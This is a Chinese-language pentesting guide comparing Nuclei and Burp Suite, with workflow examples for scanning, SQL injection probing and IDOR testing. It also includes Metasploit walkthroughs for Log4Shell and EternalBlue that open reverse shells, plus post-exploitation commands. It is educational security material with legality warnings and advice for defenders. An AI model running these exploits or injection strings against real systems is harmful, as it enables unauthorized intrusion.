# Nuclei vs Burp Suite - 工具對比與實戰指南

> **一句話區別**：Nuclei = 自動化、廣度優先（快速掃描大量目標）| Burp Suite = 手動、深度優先（深入分析單一目標）

**[🏠 返回主筆記](../資安維運與漏洞總筆記.md)** | **[🔧 Burp Suite 手冊](./Burp-Suite-實戰使用手冊.md)**

---

## 🎯 核心差異

```
Nuclei                        Burp Suite
   │                              │
   ├─ 命令列                      ├─ GUI 圖形介面
   ├─ 全自動                      ├─ 半手動
   ├─ 廣度優先                    ├─ 深度優先
   ├─ 分鐘級                      ├─ 小時/天級
   ├─ 1000 個目標                 ├─ 1 個目標
   └─ 模板固定                    └─ 自由探索
```

---

## 📊 完整對比表

| 維度 | Nuclei | Burp Suite |
|-----|--------|-----------|
| **操作方式** | 命令列、全自動 | GUI、半手動 |
| **速度** | 快（分鐘級） | 慢（小時/天級） |
| **廣度** | 高（同時掃 1000+ 目標） | 低（一次 1 個目標） |
| **深度** | 低（模板固定） | 高（可自由探索） |
| **學習曲線** | 低 | 高 |
| **費用** | 免費 | 免費 / Pro $449/年 |
| **適合角色** | 藍隊、DevSecOps | 紅隊、滲透測試師 |
| **登入後掃描** | 困難（需配置 Cookie） | 容易（攔截 Session） |
| **業務邏輯測試** | 不擅長 | 擅長 |
| **CI/CD 整合** | 容易 | 困難 |
| **模板/插件** | 5000+ YAML 模板 | 3000+ BApp 擴充 |

---

## 🎯 使用時機決策樹

```
├─ 需要快速掃描大量目標？ → Nuclei
├─ 深入測試單一應用程式？ → Burp Suite
├─ 整合進 CI/CD？ → Nuclei
├─ 測試登入後的功能？ → Burp Suite
├─ 驗證已知 CVE？ → Nuclei
├─ 測試業務邏輯漏洞？ → Burp Suite
└─ 資產盤點與風險評估？ → Nuclei
```

---

## 🔄 實戰工作流程：兩工具聯動

### 第一階段：Nuclei 廣度掃描（10 分鐘）

```bash
# 掃描公司所有子網域
subfinder -d company.com | nuclei -t cves/ -severity critical,high
```

**輸出結果**：
```
[CRITICAL] CVE-2021-44228 [http://admin.company.com]
[HIGH] SQL Injection [http://api.company.com/search]
[HIGH] XSS Reflected [http://blog.company.com/comments]
```

### 第二階段：篩選與優先級排序

```bash
# 提取 CRITICAL 漏洞
nuclei -l targets.txt -t cves/ -severity critical -json-export results.json
cat results.json | jq '.info.name,.host' | grep -A1 "CVE"
```

### 第三階段：Burp Suite 深度驗證（2 小時）

1. 導入 Nuclei 發現的目標到 Burp Target Scope
2. 手動驗證每個漏洞
3. 測試利用深度（能否 RCE、能否讀取敏感資料）
4. 截圖、記錄 PoC、評估業務影響

---

## 💡 具體場景實戰

### 場景 1：SQL Injection

**Nuclei 快速確認**：
```bash
nuclei -u https://target.com -t vulnerabilities/sqli/
```

**輸出**：
```
[HIGH] SQL Injection [https://target.com/api/search?q=test]
```

**Burp Suite 深度驗證**：
1. 攔截 `/api/search?q=test` 請求
2. Send to Repeater
3. 手動測試：
   ```sql
   q=test' AND 1=1-- (正常回應)
   q=test' AND 1=2-- (異常回應) → 確認 Boolean-based SQLi
   q=test' UNION SELECT NULL,@@version-- → 確認可以 UNION 查詢
   ```
4. 確認可以 dump 哪些資料表、是否能讀檔案
5. 撰寫完整 PoC 與修復建議

---

### 場景 2：登入後的 IDOR（Nuclei 做不到）

**為什麼 Nuclei 難以處理**：
- 需要先登入取得 Session
- 需要理解業務邏輯（哪個 ID 是合法、哪個是越權）
- 模板無法涵蓋所有業務場景

**Burp Suite 完整流程**：
1. 登入帳號 A（user_1001）
2. Proxy 攔截請求：`GET /api/orders/12345`
3. Send to Repeater
4. 修改為其他用戶ID：`GET /api/orders/12346`
5. 觀察回應：
   - ✅ HTTP 200 + 其他用戶資料 → **IDOR 漏洞確認**
   - ❌ HTTP 403 Forbidden → 授權檢查正常
6. 測試不同端點（/api/profile、/api/invoices）
7. 撰寫完整測試報告

---

### 場景 3：新 CVE 爆發（如 Log4Shell）

**Nuclei 緊急應變**（5 分鐘）：
```bash
# 掃描所有生產環境
nuclei -l all-production.txt -t cves/2021/CVE-2021-44228.yaml \
  -severity critical -o log4shell-results.txt
```

**快速確認受影響系統**：
```
[CRITICAL] CVE-2021-44228 [https://app1.prod.company.com]
[CRITICAL] CVE-2021-44228 [https://api.prod.company.com:8080]
[CRITICAL] CVE-2021-44228 [https://admin.internal.company.com]
```

**Burp Suite 深度驗證與 PoC**：
1. 針對受影響系統手動構造 JNDI Payload
2. 確認是否可實際執行 RCE
3. 測試影響範圍（能讀哪些檔案、能執行哪些指令）
4. 提供業務單位明確的風險評估

---

## 🛠️ 攻擊鏈完整對照

### Nuclei + Metasploit 攻擊鏈

```
第 1 步：Nuclei 偵察（5 分鐘）
   ↓
發現 3 個 CRITICAL CVE
   ↓
第 2 步：Metasploit 利用（每個目標 2-5 分鐘）
   ↓
取得 Shell / 控制系統
   ↓
第 3 步：Burp Suite 後滲透（深入探索內網）
```

---

## 🎯 Nuclei → Metasploit 聯動

### 完整實戰流程

**步驟 1：Nuclei 發現漏洞**
```bash
nuclei -u https://target.com -t cves/2021/CVE-2021-44228.yaml
```

**輸出**：
```
[CRITICAL] Apache Log4j RCE [https://target.com]
```

**步驟 2：Metasploit 深入利用**
```bash
msfconsole -q

msf6 > search log4shell
msf6 > use exploit/multi/misc/log4shell_header_injection
msf6 > set RHOSTS target.com
msf6 > set LHOST 192.168.1.100
msf6 > set LPORT 4444
msf6 > exploit

[*] Started reverse TCP handler on 192.168.1.100:4444
[*] Sending exploit payload...
[*] Command shell session 1 opened
→ 取得 Shell！
```

**步驟 3：後滲透**
```bash
meterpreter > sysinfo
meterpreter > getuid
meterpreter > shell
```

---

## 📊 漏洞類型 → 工具選擇矩陣

| Nuclei 發現的漏洞 | 深入利用工具 | 使用場景 |
|----------------|------------|---------|
| **SQL Injection** | sqlmap | 自動化資料庫傾倒 |
| **RCE / CVE Exploit** | Metasploit | 取得 Shell |
| **XSS** | XSStrike / Burp Suite | 構造 Payload、驗證可執行性 |
| **LFI/RFI** | Burp Suite | 手動測試路徑穿越深度 |
| **SSRF** | Burp Collaborator | 驗證外帶、讀取內部服務 |
| **弱密碼** | Hydra / Medusa | 暴力破解 |
| **子網域接管** | 手動驗證 + dig | DNS 記錄檢查 |
| **配置錯誤** | 手動驗證 | 逐一確認影響 |

---

## 🔥 Metasploit 熱門 CVE Exploit

```bash
# 查看所有可用 Exploit（2,400+ 個）
msf6 > search type:exploit

# 常見高危 CVE
msf6 > search CVE-2021-44228   # Log4Shell
msf6 > search CVE-2022-22965   # Spring4Shell
msf6 > search CVE-2017-0144    # EternalBlue (WannaCry)
msf6 > search CVE-2021-26855   # Exchange ProxyLogon
msf6 > search CVE-2019-0708    # BlueKeep (RDP RCE)
```

### 範例：EternalBlue

```bash
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS 192.168.1.50
msf6 > set LHOST 192.168.1.100
msf6 > exploit

[*] Started reverse TCP handler
[*] Connecting to target...
[*] Sending stage...
[*] Meterpreter session 1 opened
→ 取得 Windows SYSTEM 權限
```

---

## 🏋️ 合法練習環境

### 本地靶機

```bash
# DVWA（含 SQL注入、XSS、CSRF 等）
docker run -d -p 80:80 vulnerables/web-dvwa

# Metasploitable 2（故意有漏洞）
docker pull vulnerables/metasploitable2

# 完整測試流程
nuclei -u http://localhost:80 -t vulnerabilities/
sqlmap -u "http://localhost/vulnerabilities/sqli/?id=1" --dbs
```

### 線上平台

- **HackTheBox**：https://www.hackthebox.com/
- **TryHackMe**：https://tryhackme.com/
- **PortSwigger Academy**：https://portswigger.net/web-security

---

## ⚠️ 合法使用警告

### ✅ 合法場景

- 自己公司的系統（有授權）
- 有書面合約的滲透測試
- CTF 競賽
- 本地練習環境（DVWA、靶機）
- HackTheBox / TryHackMe

### ❌ 非法行為（會入獄）

- 未授權掃描他人系統
- 即使「只測試不破壞」也構成犯罪
- 掃描政府/軍事/金融系統

---

## 🎯 實戰建議

### 紅隊滲透測試師

1. **Nuclei 先跑一遍** - 找出低垂果實（easy wins）
2. **Metasploit 深入利用** - 取得初始立足點
3. **Burp Suite 後滲透** - 深入挖掘有趣的端點
4. **手動驗證** - 確認業務影響並撰寫報告

### 藍隊防禦者

1. **定期 Nuclei 掃描** - 監控新出現的漏洞
2. **理解攻擊工具** - 知己知彼，設計有效防禦
3. **SIEM 規則** - 偵測 Metasploit、sqlmap 等工具特徵
4. **WAF 規則** - 攔截常見 Exploit Pattern

---

## 📚 相關文件

- [Burp Suite 實戰使用手冊](./Burp-Suite-實戰使用手冊.md)
- [資安檢測工具完整對照表](./資安檢測工具完整對照表.md)
- [OWASP Top 10 2025 深度剖析](../frameworks/OWASP/OWASP-Top-10-2025-深度剖析.md)

---

**建立日期**：2026-07-27  
**版本**：1.0  
**維護者**：CK Chiu
